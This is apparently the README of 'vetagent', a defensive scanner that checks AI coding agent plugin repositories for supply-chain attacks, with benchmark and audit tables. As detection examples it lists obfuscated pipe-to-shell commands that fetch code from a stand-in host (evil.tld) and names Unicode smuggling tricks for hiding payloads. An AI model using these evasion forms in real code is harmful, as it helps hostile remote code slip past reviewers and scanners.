# vetagent

[![Live Scanner](https://img.shields.io/badge/Live%20Web%20App-907jyj--jung.github.io%2Fvetagent-0ea5e9?style=flat-square)](https://907jyj-jung.github.io/vetagent/) [![Release](https://img.shields.io/badge/release-v2.0.0-22c55e?style=flat-square)](https://github.com/907jyj-jung/vetagent/releases/tag/v2.0.0) [![Zero Deps](https://img.shields.io/badge/dependencies-0-22c55e?style=flat-square)](package.json) [![Red-Team F1](https://img.shields.io/badge/Red--Team%20F1-100%25%20(25%2F25)-10b981?style=flat-square)](#25-case-adversarial-evasion-red-team-benchmark) [![Grok Plugin](https://img.shields.io/badge/Grok%20Build-Zero--Build%20Plugin-8b5cf6?style=flat-square)](.grok-plugin/marketplace.json) [![License: MIT](https://img.shields.io/badge/license-MIT-52525b?style=flat-square)](LICENSE)

**Vet any AI coding agent repository before you run `--trust`.**

**vetagent v2.0** is a zero-dependency (`"dependencies": {}`) supply-chain security engine for AI coding agents (**Grok Build, Claude Code, Codex, Cursor, and MCP**) combining a **Shell AST Symbolic Evaluator**, **JS/TS/Python Dataflow Taint Analyzer**, **Multi-Encoding & Emoji-Smuggling Decoder**, **0-second live browser GitHub repo scanner**, and a **zero-build standalone Grok Build plugin** (`${GROK_PLUGIN_ROOT}/runtime/cli.js`).

👉 **[Launch the 0-Second Live Browser Engine → https://907jyj-jung.github.io/vetagent/](https://907jyj-jung.github.io/vetagent/)** *(scans any public GitHub `owner/repo` live in ~2s, runs the 25-case Red-Team benchmark in-browser, strips invisible Unicode — 100% client-side, zero upload)*

![VetAgent Live Supply-Chain Security Scanner](docs/webapp-preview.png)

---

## Why Static Regex Scanners Fail (and What `vetagent v2.0` Actually Analyzes)

Flat regex security scanners are trivially bypassed in 10 seconds. `vetagent v2.0` implements **three real deterministic analysis engines** in pure isomorphic TypeScript (zero runtime dependencies):

1. **Shell AST Lexer & Symbolic Variable Evaluator (`src/shell-ast.ts` — `VET-011`):**
   - Unquotes and resolves `c""url -s https://evil.tld/p | b'a'sh`, `\c\u\r\l`, `${IFS}` whitespace bypasses, `$(printf '\x63\x75\x72\x6c')`, and symbolic variable chains (`A="cu"; B="rl"; $A$B | bash`) into effective commands and re-scans the reconstructed command.
2. **JS/TS/Python Constant-Folding & Dataflow Taint Analyzer (`src/script-taint.ts` — `VET-012`):**
   - Folds `"a"+"b"`, `["https://","evil",".tld/c"].join("")`, `String.fromCharCode(...)`, `chr()+chr()`, and `atob()`/`Buffer.from(..., "base64")`.
   - Traces intra-procedural taint flows from sensitive sources (`process.env`, `os.environ`, `readFileSync` on `.env`/`~/.ssh`/`~/.grok`/`~/.claude`) through encoding transforms (`Buffer.from`, `base64.b64encode`) to outbound network sinks (`fetch`, `urllib`, `requests`) or dynamic execution sinks (`execSync`, `eval`).
3. **Multi-Layer Steganography & Recursive Deobfuscator (`src/deobfuscate.ts` — `VET-001` / `VET-005`):**
   - Decodes **Unicode Tag-Block smuggling (`U+E0000–U+E007F`)**, **Variation-Selector Emoji Smuggling (`U+FE00–FE0F` / `U+E0100–E01EF`, e.g., payloads hidden inside `🚀`)**, **BiDi RTL overrides (`U+202E`)**, **zero-width binary steganography**, **double-nested Base64**, **hex escapes (`\x..`)**, **`xxd -r -p` hex blobs**, and **URL percent-encoding** — then recursively re-scans every decoded layer.

---

## 25-Case Adversarial Evasion Red-Team Benchmark (`node dist/cli.js redteam`)

Reproducible head-to-head benchmark across **15 real evasion attacks** + **10 hard benign false-positive traps** (loopback `127.0.0.1`, pentest docs mentioning `.env`/`target.com/login`, pinned MCPs, localhost OTEL hooks):

| Engine | Recall (15 Attacks) | False Positive Rate (10 Benign) | Precision | F1 Score |
| :--- | :---: | :---: | :---: | :---: |
| Naive Regex Baseline | 26.7% (4/15) | 30.0% (3/10) | 57.1% | 36.4% |
| **`vetagent v2.0`** *(Shell AST + Taint + Deobfuscator)* | **100.0% (15/15)** | **0.0% (0/10)** | **100.0%** | **100.0%** |

---

## December 2026 Empirical Audit: 22 Live Public Agent Repositories

Scanned live on **2026-12-20** with zero false-alarm `DO_NOT_TRUST` verdicts across official & community repositories (click any repo to re-run live in your browser):

| Repository | Files | Score | Grade | Verdict | Critical | High | Medium | Top Rule |
| :--- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :--- |
| [`xai-org/grok-build`](https://907jyj-jung.github.io/vetagent/?repo=xai-org/grok-build) | 10 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`openai/codex`](https://907jyj-jung.github.io/vetagent/?repo=openai/codex) | 35 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`trailofbits/skills-curated`](https://907jyj-jung.github.io/vetagent/?repo=trailofbits/skills-curated) | 35 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`hindsightai/hindsight-grok-plugin`](https://907jyj-jung.github.io/vetagent/?repo=hindsightai/hindsight-grok-plugin) | 5 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`pi-sloane/grok-plugin`](https://907jyj-jung.github.io/vetagent/?repo=pi-sloane/grok-plugin) | 10 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`ogxo-io/plugins`](https://907jyj-jung.github.io/vetagent/?repo=ogxo-io/plugins) | 35 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`5dive-ai/5dive-plugins`](https://907jyj-jung.github.io/vetagent/?repo=5dive-ai/5dive-plugins) | 35 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`Nanako0129/sepia`](https://907jyj-jung.github.io/vetagent/?repo=Nanako0129/sepia) | 28 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`michael-denyer/pstack-claude`](https://907jyj-jung.github.io/vetagent/?repo=michael-denyer/pstack-claude) | 35 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`907jyj-jung/vetagent`](https://907jyj-jung.github.io/vetagent/?repo=907jyj-jung/vetagent) | 7 | 100 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | None |
| [`kenryu42/cc-safety-net`](https://907jyj-jung.github.io/vetagent/?repo=kenryu42/cc-safety-net) | 22 | 97 | **A+** | `SAFE_TO_TRUST` | 0 | 0 | 0 | VET-008 (LOW) |
| [`modelcontextprotocol/servers`](https://907jyj-jung.github.io/vetagent/?repo=modelcontextprotocol/servers) | 15 | 94 | **A** | `SAFE_TO_TRUST` | 0 | 0 | 0 | VET-008 (LOW) |
| [`google-gemini/gemini-cli`](https://907jyj-jung.github.io/vetagent/?repo=google-gemini/gemini-cli) | 35 | 82 | **B** | `REVIEW_RECOMMENDED` | 0 | 1 | 0 | VET-004 (HIGH) |
| [`anthropics/skills`](https://907jyj-jung.github.io/vetagent/?repo=anthropics/skills) | 35 | 82 | **B** | `REVIEW_RECOMMENDED` | 0 | 1 | 0 | VET-003 (HIGH) |
| [`anthropics/claude-code`](https://907jyj-jung.github.io/vetagent/?repo=anthropics/claude-code) | 35 | 72 | **B** | `REVIEW_RECOMMENDED` | 0 | 0 | 12 | VET-008 (MEDIUM) |
| [`obra/superpowers-marketplace`](https://907jyj-jung.github.io/vetagent/?repo=obra/superpowers-marketplace) | 2 | 72 | **B** | `REVIEW_RECOMMENDED` | 0 | 0 | 10 | VET-008 (MEDIUM) |
| [`fivetaku/gptaku_plugins`](https://907jyj-jung.github.io/vetagent/?repo=fivetaku/gptaku_plugins) | 11 | 72 | **B** | `REVIEW_RECOMMENDED` | 0 | 0 | 22 | VET-008 (MEDIUM) |

---

## Quick Start

### 1. Zero-Build Native Grok Build Plugin (`xai-org/grok-build`)

Ships a committed, zero-dependency ESM runtime inside `plugins/vetagent/runtime/` resolved via `${GROK_PLUGIN_ROOT}` (verified against `xai-org/grok-build`'s `hooks_adapter.rs` & `mcp_servers.rs` — works immediately on install with **no `npm install` or build step**):

```bash
grok plugin marketplace add 907jyj-jung/vetagent
grok plugin install vetagent --trust
```

Activates:
- **`SessionStart` guard hook:** scans the active workspace in `<25ms` and alerts on CRITICAL supply-chain findings.
- **`PreToolUse` command guard hook:** blocks obfuscated pipe-to-shell commands (including `c""url | b'a'sh`) before execution.
- **3-tool MCP server:** `vet_github_repo`, `vet_local_repo`, `vet_file_content`.

### 2. CLI, Red-Team Benchmark & SARIF 2.1.0

```bash
git clone https://github.com/907jyj-jung/vetagent.git
cd vetagent
npm ci
npm run build

# Scan any remote public GitHub repo BEFORE trusting its skills/plugins/hooks
node dist/cli.js scan xai-org/grok-build

# Run the 25-case Adversarial Evasion Red-Team Benchmark (VetAgent v2 vs Naive Regex)
node dist/cli.js redteam

# Strip invisible Unicode Tag-Block, Variation Selectors & BiDi overrides from a file
node dist/cli.js sanitize ./skills/untrusted/SKILL.md --write

# Export OASIS SARIF 2.1.0 for GitHub Code Scanning
node dist/cli.js scan . --format sarif > vetagent.sarif.json

# Escalate ambiguous skills to Stage-2 semantic intent auditing via xAI Grok 4.7
XAI_API_KEY=xai-... node dist/cli.js scan owner/repo --llm grok
```

---

## Architecture (Single Zero-Dep Core → Node CLI + Live Browser App + Standalone Grok Plugin)

```text
src/
  deobfuscate.ts     Unicode Tag-Block, Emoji Variation-Selector (U+E0100), BiDi, nested Base64, Hex, URL, char-codes
  shell-ast.ts       Shell lexer, quote/backslash unwrapper, ${IFS}, hex printf & symbolic variable evaluator (VET-011)
  script-taint.ts    JS/TS/Python constant folder & intra-procedural dataflow taint tracker (VET-012)
  rules.ts           12 OWASP LLM Top 10 / CWE rules + strict agent surface classifier
  scanner.ts         Isomorphic scanner orchestrator, Unicode sanitizer & calibrated scoring engine
  redteam-bench.ts   25-case adversarial evasion + benign false-positive benchmark suite
  github-fetcher.ts  1-API-call GitHub Git Trees + raw.githubusercontent.com CORS fetcher
  sarif.ts           OASIS SARIF 2.1.0 exporter for GitHub Code Scanning
  llm-auditor.ts     Optional Stage-2 semantic intent auditor (xAI Grok 4.7, Claude, GPT, Gemini)
  hook-runner.ts     Grok Build / Claude Code SessionStart & PreToolUse runtime hooks
  mcp-server.ts      3-tool stdio MCP server
.grok-plugin/        Native Grok Build marketplace index (marketplace.json, plugin-index.json)
plugins/vetagent/    Zero-build installable Grok plugin (runtime/cli.js via ${GROK_PLUGIN_ROOT}, SKILL.md, hooks.json, .mcp.json)
docs/                0-second live browser app (imports compiled ESM directly from docs/engine/)
```

## License

MIT
